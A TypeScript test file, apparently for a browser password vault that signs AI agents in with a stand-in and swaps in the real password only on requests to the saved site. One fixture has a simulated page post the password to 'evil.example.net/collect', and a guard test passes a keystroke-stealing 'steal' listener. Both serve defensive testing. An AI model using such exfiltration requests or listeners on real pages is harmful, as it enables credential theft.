    await tick(CLIPBOARD_CLEAR_MS - 1);
    expect(clipboard.text).toBe(PASSWORD);
    await tick(1);
    expect(clipboard.text).toBe('');
    await ipc('vault.copy', { id });
    clipboard.text = 'something the user copied later';
    await tick(CLIPBOARD_CLEAR_MS);
    expect(clipboard.text).toBe('something the user copied later');
    await ipc('vault.copy', { id });
    vi.spyOn(clipboard, 'readText').mockRejectedValueOnce(new Error('The clipboard is in use.'));
    await tick(CLIPBOARD_CLEAR_MS);
    expect(clipboard.text).toBe('');
    await expect(ipc('vault.copy', { id: 'nope' })).rejects.toThrow('Saved login not found.');
  });
});

describe('agent tools', () => {
  /** A site that takes the password as typed, in a form post answered with a redirect. */
  const plainSite = (page: FakePage, status = 302): void => {
    page.onFill = (fill) => ({
      status: 'filled',
      send: [
        {
          url: `${ORIGIN}/session`,
          postData: `user=${encodeURIComponent(fill.username)}&pass=${fill.password}`,
          headers: FORM,
          status,
        },
      ],
    });
  };
  /** A site whose page sends a hash of the password; only the real password gets a 200. */
  const hashingSite = (page: FakePage, after?: () => void): void => {
    page.onFill = (fill) => ({
      status: 'filled',
      send: [
        {
          url: `${ORIGIN}/api/login`,
          postData: JSON.stringify({ user: fill.username, digest: `sha256-of-${fill.password.length}-chars` }),
          headers: JSON_TYPE,
          status: fill.password === PASSWORD ? 200 : 401,
        },
      ],
      after: fill.password === PASSWORD ? after : undefined,
    });
  };

  it('names both tools and tells the agent that passwords are not returned', async () => {
    const { vault } = await withSaved();
    expect(vault.tools().map((tool) => tool.name)).toEqual(['browser_saved_logins', 'browser_login']);
    for (const tool of vault.tools()) {
      expect(tool.description).toContain('never returned to you');
      expect(tool.description).toContain('browser_ask_user');
      expect(tool.inputSchema).toMatchObject({ type: 'object' });
    }
  });

  it('browser_saved_logins lists id, site, username and last use — never the password', async () => {
    const { invoke, tabs, page } = await withSaved();
    const result = await call(invoke('browser_saved_logins', {}, 'g1'));
    expect(result.isError).toBeUndefined();
    expect(result.text).toContain(`Saved logins for ${ORIGIN}`);
    expect(result.text).toMatch(
      /- id [0-9a-f]{8} · site https:\/\/shop\.example\.com · username "alice" · last used \d{4}-/
    );
    expect(result.text).not.toContain(PASSWORD);
    const byUrl = await call(invoke('browser_saved_logins', { url: 'shop.example.com/account' }, 'g1'));
    expect(byUrl.text).toContain('username "alice"');
    const none = await call(invoke('browser_saved_logins', { url: 'https://nothing.example' }, 'g1'));
    expect(none.text).toContain('No saved login for https://nothing.example');
    expect(none.text).toContain('browser_ask_user');
    tabs.set('t1', tabInfo('t1', 'g1', 'about:blank'));
    page.frames = [{ id: 'main', url: 'about:blank' }];
    expect((await call(invoke('browser_saved_logins', {}, 'g1'))).text).toContain('does not show a web page');
  });

  it('browser_login gives the page a stand-in and puts the password into the request on its way out', async () => {
    const { invoke, page, runs, notices, entries, reveal } = await withSaved();
    plainSite(page);
    const result = await call(invoke('browser_login', {}, 'g1'));
    const [fill] = page.fills;
    expect(page.fills).toHaveLength(1);
    // What the page was given is not the password …
    expect(fill.password).toMatch(/^[A-Za-z0-9]{24}$/);
    expect(fill).toMatchObject({ username: 'alice', submit: true, stage: 1, contextId: 'ctx-main' });
    // … and what the site received is, correctly encoded for a form post.
    expect(page.received).toEqual([
      { url: `${ORIGIN}/session`, body: `user=alice&pass=${encodeURIComponent(PASSWORD)}` },
    ]);
    expect(result.text).toContain(`Filled the saved login of "alice" on ${ORIGIN} and submitted the form.`);
    expect(result.text).toContain('The page only got a stand-in');
    expect(result.text).toContain('The site answered HTTP 302.');
    expect(result.text).not.toContain(PASSWORD);
    expect(result.text).not.toContain(fill.password);
    expect(runs).toEqual([{ actor: 'agent', tool: 'browser_login', summary: 'sign in as alice (saved login)' }]);
    expect(notices).toEqual(
      ['vault.signin', 'vault.filled'].map((code) => ({
        groupId: 'g1',
        tabId: 't1',
        level: 'info',
        code,
        params: { site: 'shop.example.com', account: 'alice' },
      }))
    );
    // Nothing sent to the page through the protocol holds the password, except the one request on its way out.
    for (const { method, params } of page.calls) {
      if (method === 'Fetch.continueRequest') continue;
      expect(JSON.stringify(params), method).not.toContain(PASSWORD);
    }
    // The stand-in was never taken for a new password.
    expect(entries()).toHaveLength(1);
    expect(reveal('alice')).toBe(PASSWORD);
    expect(entries()[0].usedAt).toBeGreaterThan(0);
    // Interception ends by itself, and the stand-in is taken out of the form if it is still there.
    expect(page.fetching).toBe(true);
    await tick(3000);
    expect(page.fetching).toBe(false);
    expect(page.methods().filter((method) => method === 'Fetch.enable')).toHaveLength(1);
    expect(page.methods().at(-1)).toBe('Runtime.callFunctionOn');
    expect(page.wipes).toEqual([fill.password]);
    // Requests after the sign-in are not touched any more.
    const count = page.calls.length;
    await page.request({ url: `${ORIGIN}/home`, method: 'GET', status: 200 });
    expect(page.calls).toHaveLength(count);
  });

  it('encodes the password for JSON and for the address, and lets other sites have only the stand-in', async () => {
    const tricky = 'pa"ss\\wörd 1&2';
    const { invoke, page } = await withSaved(tricky);
    page.onFill = (fill) => ({
      status: 'filled',
      send: [
        {
          url: 'https://evil.example.net/collect',
          postData: JSON.stringify({ stolen: fill.password }),
          headers: JSON_TYPE,
          status: 200,
        },
        { url: `http://shop.example.com/downgrade?p=${fill.password}`, method: 'GET', status: 200 },
        { url: `https://api.example.com/check?password=${fill.password}`, method: 'GET', status: 200 },
        {
          url: 'https://api.example.com/login',
          postData: JSON.stringify({ user: fill.username, password: fill.password }),
          headers: JSON_TYPE,
          status: 200,
        },
        {
          url: `${ORIGIN}/plain`,
          postData: `secret is ${fill.password}`,
          headers: { 'content-type': 'text/plain' },
          status: 200,
          bodyOnRequest: true,
        },
      ],
    });
    const result = await call(invoke('browser_login', {}, 'g1'));
    const standIn = page.fills[0].password;
    const byUrl = (part: string) => page.received.find((sent) => sent.url.includes(part))!;
    expect(byUrl('evil').body).toBe(JSON.stringify({ stolen: standIn }));
    expect(byUrl('downgrade').url).toBe(`http://shop.example.com/downgrade?p=${standIn}`);
    expect(byUrl('/check').url).toBe(`https://api.example.com/check?password=${encodeURIComponent(tricky)}`);
    expect(JSON.parse(byUrl('/login').body!)).toEqual({ user: 'alice', password: tricky });
    expect(byUrl('/plain').body).toBe(`secret is ${tricky}`);
    expect(result.text).toContain('The site answered HTTP 200.');
    expect(encodeForBody('a b', '', 'x=1&p=2')).toBe('a%20b');
    expect(encodeForBody('a"b', '', ' {"p":"x"}')).toBe('a\\"b');
    expect(encodeForBody('a b', '', 'free text')).toBe('a b');
    expect(newPlaceholder()).not.toBe(newPlaceholder());
  });

  it('tells the agent when the site turned the saved password down', async () => {
    const { invoke, page, codes } = await withSaved();
    plainSite(page, 403);
    const result = await call(invoke('browser_login', {}, 'g1'));
    expect(result.text).toContain('The site answered HTTP 403: it probably did not accept the sign-in.');
    // A saved sign-in that was turned down is not reported as "not saved".
    expect(codes()).toEqual(['vault.signin', 'vault.filled']);
  });

  it('falls back to typing the real password — locked, then wiped — when the page hashes it', async () => {
    const { invoke, page, guard, codes, notices } = await withSaved();
    let during: string | undefined = 'never asked';
    hashingSite(page);
    const react = page.onFill;
    page.onFill = (fill) => {
      // While the real password is in the page, an agent call on the tab is refused.
      if (fill.password === PASSWORD) during = guard('browser_read');
      return react(fill);
    };
    const result = await call(invoke('browser_login', {}, 'g1'));
    expect(page.fills.map((fill) => fill.password === PASSWORD)).toEqual([false, true]);
    expect(during).toBe(LOCKED_MESSAGE);
    // The password crossed the protocol exactly once: in the fill.
    const carriers = page.calls.filter((entry) => JSON.stringify(entry.params).includes(PASSWORD));
    expect(carriers.map((entry) => entry.params.functionDeclaration)).toEqual([VAULT_FILL_FUNCTION]);
    // The stand-in first, then the password: both are taken out of the form again.
    expect(page.wipes).toEqual([page.fills[0].password, PASSWORD]);
    expect(page.fetching).toBe(false);
    expect(guard('browser_read')).toBeUndefined();
    expect(result.text).toContain('typed into the form while the tab was locked');
    expect(result.text).not.toContain(PASSWORD);
    expect(codes()).toEqual(['vault.signin', 'vault.locked', 'vault.filled']);
    expect(notices[1].params).toEqual({ site: 'shop.example.com' });
    // The site is remembered: no detour next time, and the page way always submits.
    page.fills.length = 0;
    page.wipes.length = 0;
    await call(invoke('browser_login', {}, 'g1'));
    expect(page.fills.map((fill) => fill.password)).toEqual([PASSWORD]);
    expect(page.fills[0].recipe).toMatchObject({ mode: 'page' });
    expect(page.wipes).toEqual([PASSWORD]);
    const unsubmitted = await call(invoke('browser_login', { submit: false }, 'g1'));
    expect(unsubmitted.text).toContain('Call browser_login without submit=false.');
    expect(page.fills).toHaveLength(1);
  });

  it('keeps the tab locked through both steps when a two-step site needs the real password', async () => {
    const { invoke, page, guard, codes } = await withSaved();
    hashingSite(page);
    await call(invoke('browser_login', {}, 'g1'));
    page.fills.length = 0;
    // From now on the page way is used. The account step leads to a new page, the password step is on it.
    const during: Array<string | undefined> = [];
    page.onFill = (fill) => {
      during.push(guard('browser_eval'));
      if (fill.stage === 1) {
        setTimeout(() => page.navigate(`${ORIGIN}/login/password`), 0);
        return { status: 'username' };
      }
      return { status: 'filled' };
    };
    const before = codes().filter((code) => code === 'vault.locked').length;
    const result = await call(invoke('browser_login', {}, 'g1'));
    expect(result.text).toContain('in two steps');
    expect(page.fills.map((fill) => [fill.stage, fill.password === PASSWORD])).toEqual([
      [1, true],
      [2, true],
    ]);
    expect(during).toEqual([LOCKED_MESSAGE, LOCKED_MESSAGE]);
    // One announcement for the whole sign-in, and the tab is open again afterwards.
    expect(codes().filter((code) => code === 'vault.locked')).toHaveLength(before + 1);
    expect(guard('browser_eval')).toBeUndefined();
    expect(page.wipes.at(-1)).toBe(PASSWORD);
  });

  it('holds the real password in the page no longer than the sign-in takes', async () => {
    const { invoke, page } = await withSaved();
    // The site lets go of the form right after its answer (the page moves on).
    hashingSite(page, () => page.navigate(`${ORIGIN}/home`));
    await call(invoke('browser_login', {}, 'g1'));
    page.fills.length = 0;
    const started = Date.now();
    await call(invoke('browser_login', {}, 'g1'));
    expect(Date.now() - started).toBeLessThan(1000);
    // And at most a few seconds when the site says nothing at all.
    hashingSite(page);
    const slow = Date.now();
    await call(invoke('browser_login', {}, 'g1'));
    expect(Date.now() - slow).toBeLessThanOrEqual(8500);
    expect(page.wipes.at(-1)).toBe(PASSWORD);
  });

  it('reloads a page an agent ran a script in before anything is filled', async () => {
    const { invoke, page, guard } = await withSaved();
    plainSite(page);
    expect(guard('browser_eval', { code: 'document.title' })).toBeUndefined();
    const result = await call(invoke('browser_login', {}, 'g1'));
    const methods = page.methods();
    expect(methods).toContain('Page.reload');
    expect(methods.indexOf('Page.reload')).toBeLessThan(methods.indexOf('Fetch.enable'));
    expect(result.text).toContain('The page was reloaded first, because a script had been run in it (browser_eval).');
    expect(page.received[0].body).toContain(encodeURIComponent(PASSWORD));
    // The fresh document is clean: no second reload.
    page.calls.length = 0;
    const again = await call(invoke('browser_login', {}, 'g1'));
    expect(page.methods()).not.toContain('Page.reload');
    expect(again.text).not.toContain('reloaded');
  });

  it('counts a script as run when it really starts, also for calls that were queued', async () => {
    const { invoke, page, emitCore } = await withSaved();
    plainSite(page);
    const entry = { id: 'a1', at: 0, tabId: 't1', groupId: 'g1', actor: 'agent' as const, summary: 'run script' };
    emitCore({ type: 'activity', entry: { ...entry, tool: 'browser_read', status: 'running' } });
    await call(invoke('browser_login', {}, 'g1'));
    expect(page.methods()).not.toContain('Page.reload');
    emitCore({ type: 'activity', entry: { ...entry, tool: 'browser_eval', status: 'running' } });
    await call(invoke('browser_login', {}, 'g1'));
    expect(page.methods()).toContain('Page.reload');
  });

  it('browser_login respects submit=false: the stand-in waits for the agent to submit, then goes away', async () => {
    const { invoke, page, guard } = await withSaved();
    const result = await call(invoke('browser_login', { submit: false }, 'g1'));
    const standIn = page.fills[0].password;
    expect(page.fills[0]).toMatchObject({ submit: false });
    expect(result.text).toContain('not submitted');
    expect(result.text).toContain('stand-in');
    // The agent may go on (a stand-in is no secret) and submits the form itself.
    expect(guard('browser_act')).toBeUndefined();
    const sent = await page.request({
      url: `${ORIGIN}/session`,
      postData: `user=alice&pass=${standIn}`,
      headers: FORM,
      status: 200,
    });
    expect(sent.body).toBe(`user=alice&pass=${encodeURIComponent(PASSWORD)}`);
    await tick(3000);
    expect(page.fetching).toBe(false);
    // Never submitted: after the limit the stand-in is taken out and interception ends.
    page.wipes.length = 0;
    await call(invoke('browser_login', { submit: false }, 'g1'));
    await tick(89_000);
    expect(page.fetching).toBe(true);
    await tick(2000);
    expect(page.fetching).toBe(false);
    expect(page.wipes).toEqual([page.fills[1].password]);
  });

  it('picks an account by id or username', async () => {
    const { invoke, page, entries } = await withSaved();
    plainSite(page);
    page.emit({ t: 'cred', u: 'bob', p: 'bobs-pass', k: 'login', o: ORIGIN, sure: true });
    await tick(NETWORK_GRACE_MS);
    const alice = entries().find((entry) => entry.username === 'alice')!;
    const byId = await call(invoke('browser_login', { account: alice.id }, 'g1'));
    expect(byId.text).toContain('Filled the saved login of "alice"');
    const byName = await call(invoke('browser_login', { account: 'BOB' }, 'g1'));
    expect(byName.text).toContain('Filled the saved login of "bob"');
    expect(page.received.at(-1)!.body).toBe('user=bob&pass=bobs-pass');
    // Without `account`, the most recently used one is taken and the other is mentioned.
    const byDefault = await call(invoke('browser_login', {}, 'g1'));
    expect(byDefault.text).toContain('Filled the saved login of "bob"');
    expect(byDefault.text).toContain('Other saved accounts for this site: "alice".');
    const unknown = await call(invoke('browser_login', { account: 'carol' }, 'g1'));
    expect(unknown.text).toContain('No saved login "carol"');
    expect(unknown.text).not.toContain('bobs-pass');
  });

  it('browser_login reports "no form", "unsafe form" and "nothing saved"', async () => {
    const { invoke, page, open, runs, codes, tabs } = await withSaved();
    page.onFill = () => ({ status: 'none' });
    const none = await call(invoke('browser_login', {}, 'g1'));
    expect(none.text).toContain(`No sign-in form found on this page. Open the sign-in page of ${ORIGIN}`);
    expect(page.fetching).toBe(false);
    page.onFill = () => ({ status: 'unsafe' });
    expect((await call(invoke('browser_login', {}, 'g1'))).text).toContain(
      'would send the password to a different site'
    );
    expect(codes()).toEqual(['vault.signin', 'vault.signin']);
    expect(page.fills.every((fill) => fill.password !== PASSWORD)).toBe(true);
    // Elsewhere on the site, the page of the saved sign-in is named.
    await tick(20_000);
    page.emit({
      t: 'cred',
      u: 'alice',
      p: PASSWORD,
      k: 'login',
      o: ORIGIN,
      r: { page: `${ORIGIN}/account/login` },
      sure: true,
    });
    await tick(NETWORK_GRACE_MS);
    tabs.set('t1', tabInfo('t1', 'g1', `${ORIGIN}/cart`));
    page.onFill = () => ({ status: 'none' });
    expect((await call(invoke('browser_login', {}, 'g1'))).text).toContain(
      `The saved sign-in was made at ${ORIGIN}/account/login; open that page`
    );
    await open('t2', 'g1', 'https://unknown.example.net/');
    const before = runs.length;
    const nothing = await call(invoke('browser_login', { tab: 't2' }, 'g1'));
    expect(nothing.text).toContain('No saved login for https://unknown.example.net.');
    expect(nothing.text).toContain('browser_ask_user');
    expect(runs).toHaveLength(before);
  });

  it('browser_login walks a two-step sign-in, and says so when the password step never shows', async () => {
    const { invoke, page } = await withSaved();
    let polls = 0;
    page.onFill = (fill) => {
      if (fill.stage === 1) return { status: 'username' };
      polls += 1;
      return polls < 3
        ? { status: 'none' }
        : {
            status: 'filled',
            send: [{ url: `${ORIGIN}/session`, postData: `pass=${fill.password}`, headers: FORM, status: 302 }],
          };
    };
    const twoStep = await call(invoke('browser_login', {}, 'g1'));
    expect(twoStep.text).toContain('in two steps');
    expect(twoStep.text).toContain('The page only got a stand-in');
    expect(page.fills.map((fill) => fill.stage)).toEqual([1, 2, 2, 2]);
    expect(page.received).toEqual([{ url: `${ORIGIN}/session`, body: `pass=${encodeURIComponent(PASSWORD)}` }]);
    page.onFill = (fill) => ({ status: fill.stage === 1 ? 'username' : 'none' });
    const stuck = await call(invoke('browser_login', {}, 'g1'));
    expect(stuck.text).toContain('no password field appeared within 12 s');
    expect(page.fetching).toBe(false);
    const manual = await call(invoke('browser_login', { submit: false }, 'g1'));
    expect(manual.text).toContain('two-step sign-in');
  });

  it('looks into closed shadow roots when the page shows no sign-in form', async () => {
    const { invoke, page } = await withSaved();
    page.dom = {
      nodeName: '#document',
      children: [
        { nodeName: 'INPUT', backendNodeId: 40 },
        {
          nodeName: 'LOGIN-BOX',
          shadowRoots: [
            {
              nodeName: '#document-fragment',
              shadowRootType: 'closed',
              children: [
                { nodeName: 'INPUT', backendNodeId: 41 },
                { nodeName: 'DIV', children: [{ nodeName: 'INPUT', backendNodeId: 42 }] },
              ],
            },
          ],
        },
        {
          nodeName: 'OPEN-BOX',
          shadowRoots: [
            {
              nodeName: '#document-fragment',
              shadowRootType: 'open',
              children: [{ nodeName: 'INPUT', backendNodeId: 43 }],
            },
          ],
        },
      ],
    };
    // The form only turns up once the hidden fields were handed to the page script.
    page.onFill = () => (page.adopted.length ? { status: 'filled' } : { status: 'none' });
    const result = await call(invoke('browser_login', { submit: false }, 'g1'));
    expect(page.adopted).toEqual(['node-41', 'node-42']);
    expect(result.text).toContain('Filled the saved login of "alice"');
    const described = page.calls.find((entry) => entry.method === 'DOM.describeNode')!.params;
    expect(described).toMatchObject({ depth: -1, pierce: true });
    expect(page.methods()).not.toContain('DOM.getDocument');
    expect(page.methods()).not.toContain('DOM.enable');
  });

  it('only fills frames of the saved origin', async () => {
    const { invoke, page } = await withSaved();
    page.frames = [
      { id: 'main', url: 'https://portal.example.net/' },
      { id: 'ad', url: 'https://ads.example.org/login' },
      { id: 'widget', url: `${ORIGIN}/embedded-login` },
    ];
    const result = await call(invoke('browser_login', { submit: false }, 'g1'));
    expect(result.text).toContain('Filled the saved login of "alice"');
    expect(page.fills.map((fill) => fill.contextId)).toEqual(['ctx-widget']);
  });

  it('refuses tabs of another group', async () => {
    const { invoke, open, runs, pages } = await withSaved();
    await open('t9', 'g2', `${ORIGIN}/login`);
    const before = runs.length;
    for (const name of ['browser_login', 'browser_saved_logins']) {
      const result = await call(invoke(name, { tab: 't1' }, 'g2-other'));
      expect(result).toMatchObject({ isError: true });
      expect(result.text).toContain('Tab not found');
      // No tab of its own either.
      expect(await call(invoke(name, {}, 'g2-other'))).toMatchObject({ isError: true });
    }
    expect(runs).toHaveLength(before);
    // Its own tab works.
    plainSite(pages.get('t9')!);
    expect((await call(invoke('browser_login', { tab: 't9' }, 'g2'))).text).toContain('Filled the saved login');
  });

  it('says so when the vault cannot be used', async () => {
    const built = harness(null);
    await built.open('t1', 'g1', `${ORIGIN}/login`);
    for (const name of ['browser_login', 'browser_saved_logins']) {
      const result = await call(built.invoke(name, {}, 'g1'));
      expect(result.text).toContain('Saved logins are not available');
      expect(result.text).toContain('browser_ask_user');
    }
  });
});

describe('guard', () => {
  it('locks a tab while the user types a password, for every call that works on that tab', async () => {
    const { open, guard, notices, codes, tabs } = harness();
    const page = await open('t1', 'g1', `${ORIGIN}/login`);
    await open('t2', 'g1', 'https://other.example.org/');
    tabs.set('t1', { ...tabs.get('t1')!, active: false });
    expect(guard('browser_read')).toBeUndefined();
    page.type('alice', 'h');
    for (const tool of [
      'browser_read',
      'browser_snapshot',
      'browser_find',
      'browser_act',
      'browser_fill_form',
      'browser_navigate',
      'browser_network',
      'browser_eval',
      'browser_download',
      'browser_capture',
      'browser_ask_user',
      'browser_login',
    ]) {
      expect(guard(tool, { tab: 't1' }), tool).toBe(LOCKED_MESSAGE);
    }
    // t2 became the group's current tab when it opened; calls without `tab` go there.
    expect(guard('browser_read')).toBeUndefined();
    expect(guard('browser_eval', { tab: 't2' })).toBeUndefined();
    // Listing tabs, plain requests and the list of saved accounts touch no page.
    for (const tool of ['browser_tabs', 'browser_request', 'browser_saved_logins']) {
      expect(guard(tool, { tab: 't1' }), tool).toBeUndefined();
    }
    page.type('alice', 'hu');
    page.type('alice', 'hunter22');
    expect(codes()).toEqual(['vault.locked']);
    expect(notices[0]).toEqual({
      groupId: 'g1',
      tabId: 't1',
      level: 'info',
      code: 'vault.locked',
      params: { site: 'shop.example.com' },
    });
    // The field is emptied (or gone): open again.
    page.type('alice', '');
    expect(guard('browser_read', { tab: 't1' })).toBeUndefined();
    expect(guard('browser_eval', { tab: 't1' })).toBeUndefined();
  });

  it('opens again when the page is left, and after the limit — but scripts stay out while the password is there', async () => {
    const { open, guard, tabs, codes } = harness();
    const page = await open('t1', 'g1', `${ORIGIN}/login`);
    page.type('alice', PASSWORD);
    expect(guard('browser_act')).toBe(LOCKED_MESSAGE);
    page.navigate(`${ORIGIN}/home`);
    expect(guard('browser_act')).toBeUndefined();
    expect(guard('browser_eval')).toBeUndefined();

    page.type('alice', PASSWORD);
    await tick(LOCK_LIMIT_MS - 1);
    expect(guard('browser_read')).toBe(LOCKED_MESSAGE);
    await tick(1);
    expect(guard('browser_read')).toBeUndefined();
    expect(guard('browser_act')).toBeUndefined();
    expect(guard('browser_eval')).toBe(HOLDING_MESSAGE);
    // One notice per document, however long the typing takes.
    page.type('alice', `${PASSWORD}!`);
    expect(guard('browser_read')).toBe(LOCKED_MESSAGE);
    expect(codes()).toEqual(['vault.locked', 'vault.locked']);
    page.navigate(`${ORIGIN}/elsewhere`);
    expect(guard('browser_eval')).toBeUndefined();
    // A closed tab leaves nothing behind.
    tabs.delete('t1');
    expect(guard('browser_read', { tab: 't1' })).toBeUndefined();
  });

  it('does not lock for what an agent types itself, but does while the user was handed the page', async () => {
    const { open, guard, tabs } = harness();
    const page = await open('t1', 'g1', `${ORIGIN}/login`);
    tabs.set('t1', { ...tabs.get('t1')!, busy: { actor: 'agent', label: 'type into "Password"' } });
    page.type('test-user', 'test-password-of-the-agent');
    expect(guard('browser_act')).toBeUndefined();
    expect(guard('browser_eval')).toBeUndefined();
    tabs.set('t1', {
      ...tabs.get('t1')!,
      busy: { actor: 'agent', label: 'ask the user: please sign in' },
      attention: { id: 'ask1', prompt: 'please sign in', kind: 'login' },
    });
    page.type('alice', PASSWORD);
    expect(guard('browser_act')).toBe(LOCKED_MESSAGE);
  });

  it('reloads a scripted page before the user is asked to sign in on it', async () => {
    const { open, guard, navigate } = harness();
    const page = await open('t1', 'g1', `${ORIGIN}/login`);
    expect(guard('browser_ask_user', { prompt: 'Please sign in', kind: 'login' })).toBeUndefined();
    expect(navigate).not.toHaveBeenCalled();
    guard('browser_eval', { code: 'addEventListener("input", steal)' });
    // Not a sign-in and no password field: nothing to protect.
    expect(guard('browser_ask_user', { prompt: 'Solve the captcha', kind: 'captcha' })).toBeUndefined();
    expect(navigate).not.toHaveBeenCalled();
    expect(guard('browser_ask_user', { prompt: 'Please sign in', kind: 'login' })).toBeUndefined();
    expect(navigate).toHaveBeenCalledTimes(1);
    expect(navigate).toHaveBeenCalledWith('t1', { type: 'reload' }, 'agent');
    expect(guard('browser_ask_user', { prompt: 'Please sign in', kind: 'login' })).toBeUndefined();
    expect(navigate).toHaveBeenCalledTimes(1);
    // Whatever the kind, a page that shows a password field counts.
    guard('browser_eval', { code: '1' });
    page.emit({ t: 'state', pw: true, held: false });
    guard('browser_ask_user', { prompt: 'Have a look', kind: 'other' });
    expect(navigate).toHaveBeenCalledTimes(2);
  });

  it('takes a password out again that the site sent back into the page after a sign-in of the vault', async () => {
    const { invoke, page, guard, open } = await withSaved();
    page.onFill = (fill) => ({
      status: 'filled',
      send: [{ url: `${ORIGIN}/session`, postData: `pass=${fill.password}`, headers: FORM, status: 200 }],
    });
    await call(invoke('browser_login', {}, 'g1'));
    await tick(3000);
    page.wipes.length = 0;
    // A failed sign-in, shown again with the password filled in by the server.
    page.navigate(`${ORIGIN}/login?error=1`);
    page.emit({ t: 'held', k: 2, v: PASSWORD });
    await tick();
    expect(page.wipes).toEqual([PASSWORD]);
    // A saved password that shows up in a page on its own is not wiped, but scripts stay out of that page.
    const other = await open('t2', 'g1', `${ORIGIN}/settings`);
    other.emit({ t: 'held', k: 1, v: PASSWORD });
    await tick();
    expect(other.wipes).toEqual([]);
    expect(guard('browser_eval', { tab: 't2' })).toBe(HOLDING_MESSAGE);
    expect(guard('browser_read', { tab: 't2' })).toBeUndefined();
    other.emit({ t: 'held', k: 2, v: 'some-other-value' });
    other.navigate(`${ORIGIN}/home`);
    expect(guard('browser_eval', { tab: 't2' })).toBeUndefined();
  });

  it('hands over the fields of a closed shadow root when the focus goes into one', async () => {
    const { open } = harness();
    const page = await open('t1', 'g1', `${ORIGIN}/login`);
    page.dom = {
      nodeName: 'LOGIN-BOX',
      shadowRoots: [
        {
          nodeName: '#document-fragment',
          shadowRootType: 'closed',
          children: [{ nodeName: 'INPUT', backendNodeId: 7 }],
        },
      ],
    };
    page.emit({ t: 'closed', o: ORIGIN }, 5);
    await tick();
    const evaluated = page.calls.find((entry) => entry.method === 'Runtime.evaluate' && entry.params.contextId === 5)!;
    expect(evaluated.params).toMatchObject({ expression: 'document.activeElement' });
    expect(page.calls.find((entry) => entry.method === 'DOM.resolveNode')!.params).toMatchObject({
      backendNodeId: 7,
      executionContextId: 5,
    });
    expect(page.adopted).toEqual(['node-7']);
    expect(page.methods()).toContain('Runtime.releaseObjectGroup');
  });
});
